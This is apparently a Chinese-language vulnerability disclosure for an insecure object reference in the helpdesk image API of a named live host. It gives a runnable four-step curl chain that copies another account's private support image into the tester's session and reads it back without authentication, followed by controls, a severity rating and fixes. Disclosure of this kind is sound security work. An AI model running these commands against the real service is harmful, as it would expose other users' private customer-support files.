# helpdesk/image 不校验 batchId 归属 → 他人私有客服图片被搬入自会话并匿名读回

## 0. 前置
- 两枚自助注册的低权账号（E=验证者，F=受害者对照），普通用户即可
- 一个合法 PNG（自造测试图，勿投真实证件/真实客户资料）
- 信道铁律：`curl -sk --noproxy '*' --http1.1 --resolve api.turstatic.com:443:13.228.139.150 -H 'Host: api.turstatic.com'`（走平台 mitm 代理对该域 TLS 握手异常 = 最常见假阴性）
- 不需要 `/helpdesk/start`：营业窗口关闭时 `helpdesk/text` 仍能自动建会话

## 1. 四步链（照抄可跑）

```bash
H=api.turstatic.com; IP=13.228.139.150
C=(--noproxy '*' -sk --http1.1 --resolve $H:443:$IP -H "Host: $H" -H 'Content-Type: application/json')

# ① E 建立自有会话（SessionId 用自有 32hex + 4 位数字后缀）
curl "${C[@]}" -H "Authorization: Bearer <E token>" -X POST --data-binary \
 '{"SessionId":"<32hex>7777","Text":"baseline suffix7777","Type":1}' \
 "https://$H/api/v1/helpdesk/text"
# ⇒ 200 / 13B {"errcode":0}；GET /api/v1/helpdesk/history?id=<32hex>7777 可读回该条

# ② F 申领自己的批次并上传（证明对象真实存在且属于 F）
curl "${C[@]}" -H "Authorization: Bearer <F token>" -X POST --data-binary \
 '{"action":"helpdesk","files":[{"fileKey":"image","fileName":"f.png","contentType":"image/png","contentLength":77}]}' \
 "https://$H/api/v1/upload/request"
# ⇒ 200 / 628B {"data":{"BatchId":"<F 的 32hex>","Files":[{"FileKey":"image","Url":"https://cdn.../staging/helpdesk/<32hex>/image?Expires=...&Signature=..."}]},"errcode":0}

curl "${C[@]}" -X PUT -H 'Content-Type: image/png' --data-binary @f.png "<上一步的 Url>"
# ⇒ HTTP 200 / Content-Length: 0 / ETag == md5sum f.png（对象真实落地）

# ③ 决定性：E 提交 F 的 batchId（服务端不校验归属）
curl "${C[@]}" -H "Authorization: Bearer <E token>" -X POST --data-binary \
 '{"batchId":"<F 的 32hex>","files":[{"fileKey":"image"}],"sessionId":"<32hex>7777"}' \
 "https://$H/api/v1/helpdesk/image"
# ⇒ 200 / 13B {"errcode":0}      ← 若做了归属校验应 403/errcode 6

# ④ 服务端把它复制成 E 会话名下的新对象键，并匿名读回
curl "${C[@]}" -H "Authorization: Bearer <E token>" \
 "https://$H/api/v1/helpdesk/history?id=<32hex>7777"
# ⇒ 新增一条 type=2 body="/api/hdimage?id=helpdesk%2F7777-<新随机32hex>.png"

curl "${C[@]}" -o got.png -D hdr.txt \
 "https://$H/api/hdimage?id=helpdesk%2F7777-<新随机32hex>.png"     # 不带任何 Authorization/Cookie
# ⇒ HTTP 200 / image/png / Cache-Control: public, max-age=2592000
#   md5sum got.png == md5sum f.png（逐字节一致）
```

## 2. 判据（三条同时）
1. **他人 batchId 被接受**：HTTP 200 + `{"errcode":0}`（不是 403 / `errcode 6`）。
2. **服务端生成新对象键**：history 出现 `helpdesk/<自身会话数字后缀>-<服务端新随机32hex>.png`；第二段由服务端每次新生成、**非 batchId 派生**、客户端不可指定（同批 4 次提交第二段各不相同）。
3. **匿名读回字节一致**：完全不带 Authorization/Cookie GET `/api/hdimage` → 200，md5 与 F 上传件相同。

## 3. 阴性/边界对照（防误报）
- 随机不存在的 batchId → `errcode 6`（storage 类错误），说明不是“任意 batchId 都放行”。
- 匿名调 `POST /api/v1/helpdesk/image` → 401/74（搬移侧需要一枚低权 token）。
- `/api/hdimage` 读穿越键（`id=helpdesk%2F..%2F...`）→ 500 / errcode 9999（前缀白名单 + 前缀绑定签名），故不能直接读他人 staging 对象。
- 显式 body 里的 `serviceCode` 被忽略，键前缀只取会话 SessionId 的纯数字后缀（3–7 位）。

## 4. 影响与定级
- 成立：跨账号对象引用被服务端接受并产生真实业务效果（对象复制 + 匿名可读，双向可复现）⇒ 他人的私有客服附件可被公开托管/读取。
- 未升 high：batchId 为服务端随机 32hex、不可枚举；本轮未发现 batchId 泄露渠道；读回需“先引用进自己会话”这一步，不能直接读他人 staging 对象。定 medium。
- 不要夸大成“可读取他人全部历史客服图片”：只能读被引用进来的那一个对象。

## 5. 失败时的常见原因
1. `errcode 6` → batchId 不存在，或该批次尚未 PUT 过对象（先去 upload/request + PUT 落地）。
2. 匿名 401 → 你打的是 `helpdesk/image`（搬移口）；读回口是 `/api/hdimage?id=...`。
3. 读回 403 MissingKey → 你用了 cdn 直链或裸预签名 URL；读回只走平台 `/api/hdimage`。
4. history 里没出现新键 → sessionId 不是 32hex + 3–7 位纯数字后缀，或该会话不属于当前 token 主体。
5. 全部 000/TLS EOF → 走了代理，改 `--noproxy '*' --resolve` 钉源站。

## 6. 修复方向
- `helpdesk/image` 必须校验 batchId 归属（batch 创建者 == 当前 token 主体）且限定 action 命名空间；
- 会话对象键应绑定不可猜测的服务端 ID 并在读回时校验归属，而非仅靠前缀白名单 + 前缀签名；
- 读回口加鉴权或短期一次性签名，去掉 `public, max-age` 长缓存。